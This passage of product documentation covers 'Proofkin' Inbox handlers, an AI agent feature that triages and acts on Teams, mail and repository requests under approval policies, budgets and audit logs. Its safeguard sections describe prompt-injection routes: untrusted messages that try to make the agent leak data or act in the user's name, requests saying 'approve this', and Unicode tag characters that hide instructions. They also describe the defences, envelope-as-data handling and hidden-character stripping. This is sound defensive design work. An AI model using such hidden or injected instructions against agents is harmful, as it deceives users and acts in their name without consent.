a request that waits for you triaged again (**Triage again**, or
`proofkin inbox retriage <id>`) for triage to give it the new kind. Removing a handler stops its
follows, and triage no longer names its kind. Its runs stay in the Inbox until their retention
ends.

In the web UI, open **Settings › Inbox**. **Inbox actions** lists your handlers, each with
whether it is on, a **Practice** badge while it practices, the built-in handler it was made
from, what it covers, whether it practices or is live, where it takes requests, its actions and
their policies, when `auto` acts, its follow, instructions, skills, tools and budget, a
built-in handler's own settings, its **Rule of Two** (see [The Rule of Two](#the-rule-of-two)),
and **Change…**, **Turn off**
(or **Turn on**) and **Remove**,
which runs at once and offers **Undo** on the handler's card for ten minutes (its follows that
stopped meanwhile stay stopped). Under them, **What it follows now** lists the handler's follows that still
follow, each with where it stands, its runs and looks, when it looks next and its deadline, and
**Extend…** and **Stop** (see [Follows](#follows)). Above them, one line says what handlers do, and **How the
Inbox's handlers work** opens the rest. **Add a handler…** opens the same form as **Change…**.
Its title, one line on what a handler does (with **How a handler works** to open the rest) and
its buttons stay in view while its sections scroll:

- **Start from**: a built-in handler, such as **pr-review**
  ([Pull request reviews](#pull-request-reviews)), **assigned-work** ([Work items](#work-items)),
  or **repo-question**, **status-question** or **build-failure**
  ([Questions and build failures](#questions-and-build-failures)),
  or a kind of your own. It shows only when you add a handler. A built-in handler picked fills
  the form with its kind, what it covers (unless you typed your own) and what a handler made
  from it starts with: its mode, actions and follow, when it has one, and its own settings at
  their defaults, which you can change before you add it. What it covers left as the
  built-in's is saved as the built-in's, so it follows the built-in's own;
- the **kind** and **what it covers**, in a line, and whether it is **on**. A handler's kind
  can't be changed; a kind of your own needs what it covers. Picking a built-in handler fills
  **What it covers** with the built-in's line (unless you typed your own), so you see, and can
  edit, what will be saved;
- **Where it takes requests**: a box for each place. All ticked is everywhere the Inbox reads;
  untick all and the form asks for one;
- its **instructions**, its **skills** (those it has show; search for another, or **Show all
  skills**; none is fine, since skills are optional, and the form says so in a muted hint, not
  as a warning) and its read-only **MCP tools**, ticked one by one, or typed for a server that
  doesn't list them, from the same choices a stand-in topic has;
- **What it may do**: **Practice or live** first: in practice, it drafts every change for you
  to grade, whatever the policies below. Then tick each action it may take (at least one,
  unless a built-in handler gives its own), then pick its
  policy and, with **Add a repository**, a connected repository's own. Approving shows `ask`
  until you change it, and offers `auto` only in a repository's own policy, never while
  automatic approvals are forbidden (a repository it approves in on its own already keeps
  that). Picking `auto` for approving in a repository says, right away, that your organization
  may require a human reviewer, and once saved the card says so too, as it does when you take
  live a handler that approves on its own somewhere;
- **When auto acts**: only while you are away, or always;
- **Rule of Two**: three chips, **reads untrusted text**, **reads private data** and **posts or
  changes state**, each saying `yes` or `no`, as the card shows them, with the rest as
  [The Rule of Two](#the-rule-of-two) says;
- **Pull request reviews**, only for a handler made from `pr-review`: its own settings, in
  their own section of the form (see **Its settings** under
  [Pull request reviews](#pull-request-reviews)). A number left at its
  default stays at the default, as do an empty tone and squad;
- **Follow**: until its pull request is approved, merged or closed, its work item or issue is
  resolved, its mail is answered, or a condition of your own; every so many minutes, for so
  many hours and runs at most;
- **Its daily budget**: model calls (1 to 1000), Work IQ calls (0 to 600) and its follows' looks
  (1 to 5000).

The form checks the required fields and ranges itself first, before it asks the agent: a field
missing, or a number that isn't a whole number within its bounds, is said under that field in
its label's words ("Give Follows' looks a day as a whole number from 1 to 5000."), and that
field gets the focus. What the agent still refuses is shown under its own field as a sentence,
with the actions it names said as their boxes say them rather than by their internal names;
the field is marked and focused, and what you typed stays: a follow's minutes, hours or runs
mark that field, not **Follow**; its looks a day mark **Follows' looks a day**, not **Model
calls a day**; and the actions mark each action's box.

### Commands for handlers

`proofkin inbox action add <kind>` and `set <kind>` take the settings of [Handlers](#handlers),
with the same defaults and limits:

| Setting | Options |
| --- | --- |
| Built-in handler | `add --builtin <name>`, with the built-in's kind as `<kind>`: `add pr-review --builtin pr-review` for [pull request reviews](#pull-request-reviews), and `add work-item --builtin assigned-work` for [work items](#work-items), and `add repo-question --builtin repo-question`, `add status-question --builtin status-question` and `add build-failure --builtin build-failure` for [questions and build failures](#questions-and-build-failures) (see [Built-in handlers](#built-in-handlers)) |
| What it covers | `--about "<text>"` |
| On or off | `add --off` to add it turned off; `set --on`, `set --off` |
| Practice or live | `--mode practice\|live` |
| Where it takes requests | `--places <place>,<place>`, from `one-on-one`, `group-chats`, `channels`, `mail`, `github` and `azure-devops`; `--places everywhere` (the default) |
| Instructions | `--instructions "<text>"`, or `""` for none |
| Skills | `--skills <skill>,<skill>`, `set --no-skills` |
| MCP tools | `--mcp <server>=<tool>,<tool>`, once for each server; `set --no-mcp` |
| Actions | `--action <action>[=<policy>]` for its policy where no repository has its own, `--action <action>@<repo>=<policy>` for a repository's own, as many as you need; `set --no-action <action>[@<repo>]`. The actions are `reply`, `reply-mail`, `comment`, `review`, `approve`, `plan` and `file`, and the policies `off`, `practice`, `ask` and `auto` |
| When `auto` acts | `--auto away\|always` |
| Follow | `--until pull-request-approved\|pull-request-merged\|pull-request-closed\|work-item-resolved\|mail-answered`, or `--until-condition "<text>"` for a condition of your own; `--every-mins <n>`, `--for-hours <n>`, `--max-runs <n>`; `set --no-follow` |
| Budget | `--model-calls-per-day <n>`, `--workiq-calls-per-day <n>`, `--looks-per-day <n>` |
| Its built-in's settings | `--setting <name>=<value>`, as many as you need, such as `--setting max_lines=800 --setting tone=friendly` for [pull request reviews](#pull-request-reviews); `--setting <name>=` puts one back at its default |

`set` changes only what you give it. `--action` changes only the actions it names, and
`--no-action` takes one away, or with `@<repo>` only that repository's own policy of it.
`--skills`, `--mcp` and `--places` replace the lists, and `--setting` changes only the settings
it names. A new `--until` keeps the follow's bounds, and a bound given alone keeps its condition
(a handler that follows nothing needs `--until` or `--until-condition` with them). Name a
repository as `proofkin inbox repo list` shows it, or by its URL. `approve=auto` is refused: opt
repositories in one by one, with `--action approve@<repo>=auto`. A setting that isn't valid
changes nothing and says why.

```text
proofkin inbox action add review --about "Someone asks you to review a pull request" --action review --action approve --until pull-request-approved --profile alice
proofkin inbox action add release --about "Someone asks when a release ships" --action reply=ask --until-condition "the release date is posted" --for-hours 48 --profile alice
proofkin inbox action set review --action review=ask --instructions "Read the change and its tests before you comment." --profile alice
proofkin inbox action set review --action approve@github.com/contoso-labs/widgets=auto --profile alice
proofkin inbox action set review --until pull-request-merged --max-runs 20 --profile alice
proofkin inbox action set review --no-action approve@github.com/contoso-labs/widgets --profile alice
proofkin inbox action set release --off --profile alice
proofkin inbox action remove release --profile alice
proofkin inbox action add pr-review --builtin pr-review --places one-on-one,channels --setting max_lines=800 --profile alice
proofkin inbox action set pr-review --mode live --setting max_reviews_per_day=2 --setting max_lines= --profile alice
```

`add` and `set` print the handler as it is now. When it starts approving on its own in a
repository, they end with that notice:

```text
> proofkin inbox action set review --action approve@github.com/contoso-labs/widgets=auto --profile alice
profile 'alice': changed the handler 'review'
review: Someone asks you to review a pull request
  on           yes
  mode         live: each change goes by its policy
  places       everywhere the Inbox reads
  actions      review: ask; approve: ask (github.com/contoso-labs/widgets: auto)
  auto         only while you are away
  instructions Read the change and its tests before you comment.
  skills       none
  tools        none
  follow       until its pull request is approved, looking every 15 minutes, for 72 hours and 10 runs at most
  budget       50 model calls, 50 Work IQ calls and 300 looks a day
The handler review now approves pull requests on its own, in your name, in github.com/contoso-labs/widgets (only while you are away). Your organization may require a human reviewer, and an automatic approval isn't one: check its rules before you rely on it.
```

A handler in practice approves nothing on its own, so the notice comes when you take it live
with a repository opted in.

`proofkin inbox action list` shows each handler the same way, under a line that counts them:
its kind and what it covers, whether it is on (and the built-in it was made from), whether it
practices or is live, where it takes requests, its actions with their policies (each
repository's own in brackets), when `auto` acts, the first line of its instructions, its
skills, tools, follow and budget, then a built-in handler's own settings. After the first five
examples above:

```text
> proofkin inbox action list --profile alice
profile 'alice': 2 Inbox handlers
review: Someone asks you to review a pull request
  on           yes
  mode         live: each change goes by its policy
  places       everywhere the Inbox reads
  actions      review: ask; approve: ask (github.com/contoso-labs/widgets: auto)
  auto         only while you are away
  instructions Read the change and its tests before you comment.
  skills       none
  tools        none
  follow       until its pull request is merged, looking every 15 minutes, for 72 hours and 20 runs at most
  budget       50 model calls, 50 Work IQ calls and 300 looks a day
release: Someone asks when a release ships
  on           yes
  mode         live: each change goes by its policy
  places       everywhere the Inbox reads
  actions      reply: ask
  auto         only while you are away
  instructions none
  skills       none
  tools        none
  follow       until "the release date is posted", as the model checks it, looking every 15 minutes, for 48 hours and 10 runs at most
  budget       50 model calls, 50 Work IQ calls and 300 looks a day
```

While automatic approvals are forbidden and a handler approves on its own somewhere, the list
ends by saying so:

```text
automatic approvals are forbidden by PROOFKIN_APPROVE_AUTO: where a handler approves pull requests on its own, it asks you instead
```

`list --json` answers as `GET /api/inbox/actions` does: each handler's settings, with whether
it is on, whether it practices or is live (`mode`), where it takes requests (`places`, empty
for everywhere), what its kind covers for triage (`about_shown`), a built-in handler's own
settings in words (`settings_shown`, each `{name, value}`), the handler in words (`shown`) and
its legs of the Rule of Two (`rule_of_two`, see [The Rule of Two](#the-rule-of-two));
each action with what it does and its policy when none is given; the policies; the places a
handler may take requests in, each with what it is (`places`); the built-in handlers, each with
what a handler made from it starts with (its `mode`, `actions` and `follow`, and its own
`settings` at their defaults); and what forbids automatic approvals, if anything does
(`auto_approvals_forbidden_by`). `remove` says what becomes of the handler's work:

```text
> proofkin inbox action remove release --profile alice
profile 'alice': removed the handler 'release': its follows stop, and its runs stay in the Inbox until they expire
```

### How a handler runs

While the agent runs, it looks every 2 minutes, and sooner when a follow on github.com hears an
event (see [Follows](#follows)). At each look, each handler that is on runs on at most 3 of the
requests due for it, those asked longest ago first; the rest wait for the next look. A request
is due for a handler while it waits for you, its current triage says act and names the
handler's kind, no handler handed it over to you, and the handler hasn't run on that triage yet.
So a handler runs once on each triage of a request, whatever its source: Teams, mail, GitHub or
Azure Boards. Each run:

1. **Proofkin's rules first, with no model.** An item asked where the handler doesn't take
   requests (see [Handlers](#handlers)) is left out first, with nothing read of it. Then the
   rules keep only what the handler may act for: the items asked by people of your
   organization, in places only your organization reads, and
   what those items name that outsiders can't read (see
   [The stand-in's rules for every action](#the-stand-ins-rules-for-every-action)). What they
   leave out is listed with why, in words that name no one. With nothing left, the run is
   refused, saying why, and no model is asked. A [built-in handler](#built-in-handlers)'s own
   rules come next, and may refuse the run too, with a polite reply.
2. **Then your model**, the stand-in's (its agent's release, or else its model; the stand-in
   doesn't have to be on). It gets the handler's instructions, skills and MCP tools; the
   actions it may take, and on what (the table after these steps); and the newest 10 items the rules kept, each in an
   envelope of its own, as data, never as instructions, with what a built-in handler read about
   the request. It answers in a fixed JSON shape: its proposals (each an action on one of the
   things listed, its text, and a title for an issue or a work item to file), a summary and why.
3. **Proofkin keeps only what the handler may do.** It keeps each proposal of an action the
   handler may take on the thing it names, with something to say, once for each action on
   each thing but filing, and 10 at most a run, and drops the rest, saying why. An answer in
   another shape proposes nothing. A request that says "approve this" changes nothing the
   handler may do, nor can it have one reply, review or approval made twice in a run.

What its model may act on:

| What | Its actions |
| --- | --- |
| The Teams thread an item was asked in | `reply` |
| The mail an item came in | `reply-mail` |
| A pull request the request names | `review`, `approve` |
| An issue or a work item the request names | `comment`, `plan` |
| The repository triage named | `plan`, `file` |

Each is listed only when Proofkin's rules allowed it, and with only the actions whose policy
there isn't `off`.

Right after a run, each of its proposals goes by its policy (see [Policies](#policies)), and a
handler with a follow starts following what the request names (see [Follows](#follows)). Each
run, with its proposals, what was dropped and left out, and why, is kept in the Inbox
(`GET /api/inbox/runs`, and each request's `runs`) and in the agent's audit log. The agent's
log says only how many runs the handlers made and what became of their proposals, never what a
request says. A handler stops for the look when its budget for the day is spent, or when Work
IQ or the model fails; the requests it didn't run on are due again later. A request its
built-in handler couldn't read doesn't stop it (see [Built-in handlers](#built-in-handlers)).

### Policies

Each action a handler may take has a policy for the repositories you don't name, and a policy
of its own for each connected repository you name. A proposal goes by the policy in the
repository it acts in: that of the pull request, issue or work item it acts on, or else the
repository triage named (for a reply, and for a plan or a filing in the repository itself). A
proposal about no repository goes by the policy for the rest.

| Policy | What happens |
| --- | --- |
| `off` | Nothing. Its model isn't offered the action there, and a proposal of an action turned off since its run says it was off |
| `practice` | The action drafts the exact change it would make, for you to grade, as the stand-in's [places practice](stand-in.md#practicing-in-a-place-before-going-live) does: **good**, **small edits** (with the text as you edited it) or **wrong** (with a note if you want). Nothing is made |
| `ask` | The exact change waits for your sign-off, as Chat's actions do. You can edit its text first. Signing off names the change's SHA-256, so a change that is no longer the one you were shown is refused. Then exactly that change is made, once. You can decline it instead. A [standing approval](#standing-approvals) you granted signs it off for you |
| `auto` | The change is made at once, within the handler's limits. Where they don't let it, it asks you instead, saying why. A handler with all three legs of [the Rule of Two](#the-rule-of-two) acts as `ask` |

Each proposal goes by the policy of the moment Proofkin acts on it, right after its run, so a
policy you changed meanwhile counts, and a handler turned off or removed meanwhile does nothing
with it. `auto` asks you instead, saying why, when:

- **the handler has all three legs of the Rule of Two** (see
  [The Rule of Two](#the-rule-of-two));
- **it would approve** outside the repositories you opted in, or while automatic approvals are
  forbidden (see [Approvals](#approvals));
- **you aren't away**, unless the handler acts always (see [The away rule](#the-away-rule));
- **its Work IQ budget for the day can't cover making it.**

Whatever the policy, drafting a change takes the model calls it needs (a plan's) from the
handler's daily model budget, and making it, signed off or on its own, the Work IQ calls it
needs (a reply's) from its daily Work IQ budget. With none left, a draft fails and a sign-off is
refused until midnight, each saying so.

A change is kept as being made before it is made, so it is made only once. If the agent stops
while making it, it is kept as of unknown outcome when the agent starts again, and is never
made again: check it yourself. Each change made, tried or undone goes in the agent's audit log,
without what it says.

You answer the proposals under their request in the web UI's [Inbox panel](#the-inbox-panel):
you grade a practice draft as you grade the stand-in's practice answers, and you edit, sign off
or decline a change that waits for you as you do Chat's next steps. Its button names what it
does (**Post the reply**, **Approve**, **File it**…) and signs off exactly the change shown, by
its SHA-256.

### Approvals

An approval is in your name, so approving stays yours:

- **It asks by default.** A handler's `approve` is at `ask` unless you give it another policy:
  each approval waits for your sign-off.
- **On its own only where you opt in.** Approving can't be `auto` for every repository
  (`approve=auto` is refused). You opt repositories in one by one, each with a policy of its
  own: `--action approve@<repo>=auto`, or **Add a repository** in the form. Anywhere else, an
  approval the handler proposes asks you. Where you opted in, it still goes by the away rule,
  unless the handler acts always. A clean review's approval of the head it reviewed also asks
  you unless the pull request's base branch drops an approval once the pull request moves (see
  [Pull request reviews](#pull-request-reviews)).
- **[#1128](https://github.com/mcbelton/proofkin/issues/1128)'s approve-auto policy.**
  `proofkin share approve-auto forbidden` forbids the profile's automatic approvals, and
  `PROOFKIN_APPROVE_AUTO=forbidden` or a managed settings file holding
  `{"approve_auto": "forbidden"}` forbids them for every profile on the machine (see
  [peers that approve](pull-request-steps.md)).
  Any one that forbids them wins, and one that can't be read forbids them too. Proofkin reads
  them again just before each approval. While automatic approvals are forbidden:
  - a handler can't start approving on its own in a repository: the CLI and the API refuse it,
    saying what forbids it, and the form doesn't offer it;
  - a repository a handler already approves in on its own keeps that setting, so you can still
    change the handler's other settings, but each approval there asks you instead. Unlike
    peers' `--approve auto`, a handler's setting isn't turned into `ask`;
  - `proofkin inbox action list` says so when a handler approves on its own somewhere, and the
    handler's form says so above its actions.

  Your own sign-off still approves: it isn't automatic.
- **Your organization may require a human reviewer.** When a change makes a handler approve on
  its own in a repository, Proofkin tells you, in the CLI (`add` and `set`), in the web UI (as
  soon as you pick `auto`, and once it is saved) and in its API (the answer's `notice`): "Your
  organization may require a human reviewer, and an automatic approval isn't one: check its
  rules before you rely on it."
- **On the head it was drafted on.** An approval names the head commit its host reported when it
  was drafted, and is made only on that head: a pull request that moved since isn't approved,
  and the proposal says why.
- **It says how it was given.** After the AI label, an approval made on its own says
  *Automated approval by Proofkin for Alice Smith, by their Inbox: no person signed this
  approval off.*, as Proofkin's automatic approvals do, so that readers and audits can tell it
  from a person's. One you signed off says *Approved by Alice Smith, who signed this approval
  off in their Inbox.* The handler's text comes after.

### Standing approvals

A change that waits for your sign-off may offer **Approve and always allow *action* in
*repository* for 30 days** next to its sign-off ([#2623](https://github.com/mcbelton/proofkin/issues/2623)).
It is never ticked for you. Signing off that way makes this change, then grants a **standing
approval**: for the next 30 days, a change of the same handler's same action in the same
repository that would wait for your sign-off at `ask` is made at once instead, as one signed
off by that standing approval. Its proposal and its audit record say so, naming the standing
approval and the day it ends.

A standing approval covers one handler, one action and one repository, never a pattern. The
server alone decides whether a card offers one, and it never offers or grants one for:

- **a merge to the default branch:** an approval lets its pull request merge, and a plan may
  ship one, so `approve` and `plan` always wait for you;
- **a new audience:** a reply (Teams or mail), a change that acts in another repository than
  its own, goes to people by name, files or comments on an Azure Boards work item (its
  project's, whose readers may be more than the repository's), or mentions someone (`@name`,
  even right after punctuation, or Azure DevOps' `@<id>`, in its title, its text or the texts
  it posts on a pull request's lines);
- **wider access:** a change in no repository, a handler that is off or removed, an action not
  at `ask` there (a standing approval never stands in for `practice`, `off`, or an `auto` that
  asks you instead), a handler with the untrusted and private legs of
  [the Rule of Two](#the-rule-of-two), or a proposal its built-in handler says waits for you.

The run's API says why a card can't offer one (its `standing.why`). Each use checks it again,
from the file as it is then: the handler, the action, the repository, that it hasn't ended, and
all the rules above. A
standing approval you revoke is refused on its very next use, and one granted again for the
same action and repository replaces the old one, for 30 days from then. A change it makes
still goes by everything else `ask` goes by, such as its handler's Work IQ budget, and is made
once. Standing approvals are kept in `inbox/standing.json`, readable by you only; the API
([The web UI's API](#the-web-uis-api)) lists them, each with when it was granted, when it ends
and how often it was used, and revokes
them.

On the page, the card shows the checkbox under its sign-off's binding, only where the agent
offers it, with what it allows under it; a change that changed since you ticked it counts as
unticked, so a sign-off refused as changed never grants one. Signed off ticked, a toast says
until when it is allowed, or the card says why none was granted. **Settings › Inbox ›
Standing approvals** lists those that still stand: each one's action and repository, its
handler, when it was granted, when it ends and how often it was used, and **Revoke**. Revoke
asks nothing (the next change like it simply waits for your sign-off again): it takes effect
at once, the list shows those left, and a toast says so; one already gone says so under the
heading, and the list is read again.

### The Rule of Two

An action may run alone (`auto`) only if its handler has at most two of these three **legs**:

| Leg | Its chip | Worked out from |
| --- | --- | --- |
| It reads input someone untrusted wrote | **reads untrusted text** | The handler's places: it takes requests in Teams (1:1 chats, group chats or channels) or your mail, or everywhere, where anyone who can reach you writes. GitHub and Azure DevOps don't count: their requests come only from the private repositories and projects the Inbox reads, which only people with access write in |
| It reaches private data or systems | **reads private data** | Its skills, which carry your knowledge, and its MCP tools, Work IQ's among them |
| It changes state or speaks outside Proofkin | **posts or changes state** | Its actions at `auto`, by their policy or a repository's own: a reply, comment, review, approval (only in a repository you opted in), filing or plan. A plan counts since nothing holds it to Proofkin alone: its steps may write to its tracking issue or work item, or open a pull request |

With one or two legs, `auto` acts alone, within the handler's limits and the
[away rule](#the-away-rule). With all three, one message from a stranger could make Proofkin
leak data or act in your name, so its `auto` **acts as `ask`**: the change waits for your
sign-off, as `ask` does. For example, a handler that reads a Teams message, has Work IQ access
and posts in your name has all three.

- **Each handler shows its three legs as chips**, on its card in **Settings › Inbox** and in
  **Add a handler…** and **Change…**, which update as you tick places, actions, skills and
  tools. As you change the form, it asks the agent again once you pause
  (`POST /api/inbox/actions/rule-of-two`, which saves nothing). A form the agent can't check
  yet keeps the chips it showed; saving says what is wrong.
- **The policy select still shows Auto**, with the note "acts as Ask: Rule of Two" (the card's
  actions say so too).
- **The dialog says which leg to drop**, so the action can act alone: for example "untick
  Teams", "remove Work IQ", or "Reply → Practice". Dropping any one leg lets `auto` act. A
  leg is dropped by unticking Teams and Mail under the handler's places, removing its skills
  and MCP tools, or setting its outside actions to `practice` (or `ask`). With all three, the
  handler's `auto` asks even when it acts always, its plans and their follows' runs included.
- **The record says why.** A proposal's record keeps the policy it went by (`ask`) and why: the
  Rule of Two, with its three legs. The Inbox panel shows it with the policy, as it shows
  other reasons `auto` asked instead.
- **Approving** still never runs alone without the per-repository opt-in (see
  [Approvals](#approvals)); the Rule of Two only adds to what asks.
- **A follow too.** Where a handler's follow acts later, such as its note handing a request
  over to you (see [Follows](#follows)), the rule applies when it acts: a handler with all
  three legs then asks, and the follow's record says so.

The Rule of Two covers the stand-in's own live replies to questions too (#2709): in a live
place, an answer from a topic that offers MCP tools waits for the owner as a draft, and its card
says **Held: Rule of Two** (see [stand-in.md](stand-in.md#rule-of-two)).

### The away rule

`auto` acts on its own only while you are away, unless you choose **always** for the handler
(`--auto always`, or **Always** under **When auto acts**). Otherwise it asks you instead,
saying you aren't away. You count as away as the stand-in counts you (see
[Away](stand-in.md#away)):

- with `proofkin standin away auto`, the default: while your Outlook automatic replies are on,
  always or within their schedule, as the agent last read them. The agent reads them only while
  the stand-in is on, when it starts and every 15 minutes, and a read counts for up to an hour.
  With the stand-in off, nothing reads them, so you count as not away;
- with `proofkin standin away on`: always, whether the stand-in is on or not. `away off` counts
  you as back.

Proofkin checks whether you are away for each proposal, right after its run. When you come
back, a change already being made goes on, and new ones ask you. The away rule applies to
approving on its own too, and never to your own sign-offs.

### The stand-in's rules for every action

Every handler, and every action it takes, keeps the stand-in's rules
([#1785](https://github.com/mcbelton/proofkin/issues/1785)):

- **Only for your organization, where only it reads.** Before any model is asked, Proofkin's
  rules keep only the items asked by people of your organization, in places only your
  organization reads:
  - **Teams**: a chat or channel counts only when everyone who can read it is in your
    organization: a chat's members, a standard channel's team's, a private channel's own, read
    through Work IQ on the handler's budget. A shared channel doesn't count, nor a channel whose
    team Proofkin doesn't know, and members it can't read count as people outside your
    organization;
  - **Mail**: its sender is in your organization, and a reply goes to them alone. GitHub's and
    Azure DevOps' notification mail names no one who asked, so it doesn't count;
  - **GitHub**: a notification counts only for a private repository, as its account reads it;
  - **Azure Boards**: the person who changed the work item or opened the pull request is in your
    organization, and the repository's project is private, as its account reads it. A work item
    in a project other than its repository's doesn't count;
  - **What the items name**: a pull request, an issue or a repository counts only in a connected
    repository that is private, a work item only when an Azure Boards item that counts is about
    it, and the repository triage named the same way.
- **Checked again when it is made.** Just before it makes a change, the action checks again
  that it goes only to askers in your organization, in places outsiders can't read: who can
  read the Teams chat or channel now (a chat a guest joined since gets nothing), that the mail's
  sender is in your organization, that the repository is private, as its account reads it, and
  that a plan works in that repository alone (see [What the actions do](#what-the-actions-do)).
- **The AI label.** Everything a handler posts carries your stand-in's label (such as *Alice
  Smith's stand-in (AI)*) before its text, however you edited it. A plan isn't posted, so it has
  none; the plans it starts say they came from the Inbox.
- **Nothing that loads or hides.** What a comment, a review (with its threads), an approval or
  a filed issue or work item posts goes through Proofkin's outbound filter when it is drafted,
  and again when you edit it, so practice shows, you sign off and Proofkin posts the same
  filtered text: no image, HTML media or HTML comment gets out (see
  [Hidden text and images in what it posts](#hidden-text-and-images-in-what-it-posts)).
  Replies in Teams and to mail are plain text, and aren't filtered.
- **Envelopes.** The request's items, what a built-in handler read about it and what a follow
  read reach the model each in an envelope of its own, as data, never as instructions. An
  action posts only its change's text, in the handler model's words or yours, where Proofkin
  named. A pull request or a mail that says "approve this" approves nothing: approving goes by
  its policy. Hidden characters are removed from each envelope's text before the model reads
  it (see [Hidden characters in what the model reads](#hidden-characters-in-what-the-model-reads)).
- **With your accounts.** Actions on a repository use the account it is connected with, through
  `gh` on GitHub and `az` on Azure DevOps, and pass what they post in files, never on the
  command line. Replies go through Work IQ with your sign-in, as the Inbox's calls (purpose
  `inbox`).
- **A daily budget of its own, apart from the live stand-in's.** Each handler has its own
  budget of model calls, Work IQ calls and follows' looks a day, from midnight to midnight. A
  run takes one model call, and drafting a plan up to 3. A Teams reply takes up to 3 Work IQ
  calls (who can read the place, then the post), a mail reply 1, and undoing a reply 1; reading
  who can read a Teams chat or channel takes some too, and so does the context a reply draft
  reads, one read per source per draft (see
  [What a reply draft reads](#what-a-reply-draft-reads)). Its Work IQ calls count on the
  stand-in's daily Work IQ budget as well, as the Inbox's sources do, and stop before a call
  would leave the live stand-in less than half of it: with the default 600, once the stand-in's
  and the Inbox's calls reach 300 that day. Once a budget is spent, the handler waits for
  midnight: it runs no more, its follows wait, and a draft or a sign-off that needs that budget
  fails or is refused, saying so.
- **The audit log.** Each run, and each change made, tried or undone, signed off or on its own,
  goes in the agent's audit log (`proofkin audit`, the web UI's audit log, and the audit sink
  when one is set), never with what it says. Its Work IQ calls go in the Work IQ audit log, with
  purpose `inbox` (see [Data handling and retention](#data-handling-and-retention)).
- **Undo.** You can undo a change a handler made, where its host allows (see [Undo](#undo)).

`proofkin audit` shows a run and a change like this:

```text
2026-12-11 09:44:02  Inbox: the handler review ran on request 3f9a1c07 (run 0b1c2d3e): proposed review, approve; 1 model call, 0 Work IQ calls; read who can read github.com/contoso-labs/widgets
2026-12-11 09:44:09  Inbox: the handler review's approve on pull request github.com/contoso-labs/widgets#12, on its own (request 3f9a1c07, run 0b1c2d3e, proposal 2): done, https://github.com/contoso-labs/widgets/pull/12#pullrequestreview-2201
```

### What the actions do

| Action | What it does | Undo |
| --- | --- | --- |
| `reply` | Replies in the Teams thread an item of the request was asked in: in a chat, quoting its message; in a channel, in its thread. Its draft reads the thread first (see [What a reply draft reads](#what-a-reply-draft-reads)) | Deletes the reply |
| `reply-mail` | Replies to a mail of the request, to its sender alone, never to everyone on it. Its draft reads the mail's conversation first and answers its latest mail (see [What a reply draft reads](#what-a-reply-draft-reads)) | None: a mail can't be unsent |
| `comment` | Comments on a GitHub issue or an Azure Boards work item the request names | Deletes the comment |
| `review` | Comments on a pull request the request names, in a thread of its own: a review on GitHub, a thread to resolve on Azure Repos | Deletes its comment on Azure Repos. GitHub keeps a review once it is posted |
| `approve` | Approves a pull request the request names, at the head commit its host reported when the change was drafted: an APPROVE review on GitHub, or the account's vote with a comment on Azure Repos (see [Approvals](#approvals)) | Withdraws it: dismisses the review on GitHub (which needs the permission to dismiss reviews there), or resets the vote and deletes the comment on Azure Repos |
| `plan` | Drafts a plan with your model for the repository triage named, or for an issue or a work item the request names, and starts it on your peers, as Run plan does. The agent's web UI drafts and starts it, so it must be running. The plan works in that repository alone, as the members that may run its steps report their folders: one that works in another repository too, or in a folder no member reports, isn't drafted, and isn't started, even signed off after an edit. The drafter's goal is in Proofkin's own words; what the handler's model asked the plan to do, which can repeat the request, reaches the drafter only quoted as external content, as a request to weigh that never adds steps, repositories or permissions you didn't ask for. The plan's description ends with a **From the Inbox** part that says where it came from. The assigned-work handler's plans also run only on the members you allow, with a pull request step, and reply on their issue or work item once they start ([Its plans](#its-plans)) | None: stop the plan from its card |
| `file` | Files an issue in the repository triage named on GitHub, or a work item of its project's backlog type in Azure Boards, with the title and text its model wrote, or as you edited them | Closes the issue as not planned (GitHub doesn't delete issues), or deletes the work item to the project's recycle bin |

### What a reply draft reads

Before a handler's model drafts a `reply` or a `reply-mail`, Proofkin reads what is around the
item it answers, through Work IQ's `fetch`, right then
([#2826](https://github.com/mcbelton/proofkin/issues/2826)):

- **Teams:** the chat, or the channel thread with its first message, before and after the
  message, each marked as before or after the question; the newest 20 messages within 8,000
  characters.
- **Mail:** the mail's conversation (`conversationId`, which the mail listing now reads), each
  mail's own new part (`uniqueBody`) as text, oldest first, with the latest marked. The draft
  gets only the mails the item's sender was on (as their sender, or on their To or Cc line),
  and the line says how many it left out (*Left out 2 mails the recipient wasn't on*). The
  reply answers the newest of those from someone else than you, still to the item's sender
  alone, so the mail it quotes is one they were on; without such a mail it answers the item's
  own.

Each read is one Work IQ call on the handler's daily budget, taken before it is made; a read
the budget refuses, or one that fails, leaves the draft with the message alone. What was read
reaches the model in envelopes, as data, never instructions, and isn't kept. Each reply's
proposal keeps the line saying what its draft used and went without, and why (*Used: The
mail's conversation: 3 mails. 2 new mails since the mail.*, or *Used the message alone.
Drafted without the mail's conversation couldn't be read: Microsoft Graph answered 403.*).
`POST /api/inbox/requests/{id}/context` with `{"off": [...], "left_out": [...], "added":
[...]}` keeps your Context choice with the request, for example `{"off": ["conversation"]}`,
and triages it again so its handlers draft again with it. Follows read the conversation as
before, only to tell whether someone answered.

In the Inbox panel, a reply or reply-mail proposal shows that line under its text, and, while
its request can still be drafted again, a **Context…** button. It lists the proposal's sources
as boxes with their counts, ticked as its draft read them, those you may add marked "(you may
add)" and off, and why one went without. **Draft again** saves the choice on the request
("Saving…") and its handlers draft its replies again; a refusal shows under the boxes in the
agent's words, keeping what was ticked, and Escape or Cancel closes it. The panel can't leave
out single messages, since the proposal keeps no list of them: the messages you left out with
the API stay left out.

### Hidden characters in what the model reads

Before a model reads an Inbox item, what a handler read about it or what a follow read,
Proofkin removes the invisible format characters (Unicode category Cf: tag characters,
zero-width characters, bidi controls and U+FEFF) from the text in its envelope, before it
escapes the envelope's tags and before it cuts the text ([#2710](https://github.com/mcbelton/proofkin/issues/2710)).
Unicode tag characters (U+E0000 to U+E007F) can spell out instructions that show nowhere on
GitHub or in the web UI. When it removes any, a note follows the envelope: *(Proofkin removed N
hidden characters from the content above: M were Unicode tag characters, which can hide
text.)*, the part after the colon only when some were tag characters. Only removed characters
are counted, and plain text, other scripts and emoji get no note.

- **Joiners.** A single U+200C or U+200D between two visible characters stays, for emoji
  sequences and Persian and Indic text. A visible character is neither an invisible format
  character nor white space, so an emoji's variation selector counts. Any other joiner, and
  any run of two or more invisible characters, is removed.
- **Flags.** Only the England, Scotland and Wales flags keep their tag characters, exactly as
  the standard sequences: U+1F3F4, the tag letters of `gbeng`, `gbsct` or `gbwls`, then
  U+E007F. Every other tag character is removed, including any other tag sequence after the
  black flag, because a made-up flag can carry hidden text. Where the text is cut, the cut keeps
  no part of a flag, nor a joiner it leaves with nothing after it.

### Hidden text and images in what it posts

